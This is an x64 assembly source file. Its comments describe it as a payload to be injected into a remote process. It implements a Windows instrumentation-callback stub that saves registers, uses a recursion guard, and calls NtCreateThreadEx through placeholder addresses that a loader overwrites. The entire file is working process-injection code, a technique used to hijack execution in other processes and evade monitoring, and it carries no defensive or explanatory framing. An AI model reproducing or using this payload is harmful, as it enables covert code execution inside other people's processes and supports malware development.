
; payload which will be injected into remote process
; needs to be compiled to OBJ file and pull raw bytes 

PUBLIC InstrumentationCallback

.code
; Bridge needs to be passed to NtSetinformationProcess and needs to be public
; which stub that receives control from returned callback, saves state and then gives execution
; to ur cpp code


InstrumentationCallback PROC
	; save state for all registers, or kernel will thrash normal execution 
	; r10 to know where to get back 

	mov rdx, 1111111111111111h ; recursion guard
	cmp byte ptr [rdx], 0 
	je Execute_payload

	jmp restore_Execution ; if this is already set to clean
	
	
Execute_payload:
	
	mov byte ptr [rdx], 1 ; markup as to never run again 
	

	pushfq
	push rax
	push rcx
	push rdx
	push r8
	push r9
	push r10
	push r11

	; mov value to what InstrumentationBridge args expects 
	mov rcx, 4444444444444444h ; arg1 - received hThread
	xor rdx, rdx ; arg2 
	mov edx, 1FFFFFh 
	xor r8, r8 ; ObjAtt =  NULL
	mov r9, -1   ; arg4

	push 0
	push 0
	push 0
	push 0
	push 0
	push 0
	push 0
	mov rax, 2222222222222222h
	push rax

	sub rsp, 28h
	mov rax, 3333333333333333h  ; loader will over write 3333... with remote addr
	call rax  ; NtcreatethreadEx
	add rsp, 68h

	pop r11
	pop r10
	pop r9
	pop r8
	pop rdx
	pop rcx
	pop rax
	popfq
	 


restore_Execution:

	 jmp r10 ; resume back

InstrumentationCallback ENDP
END
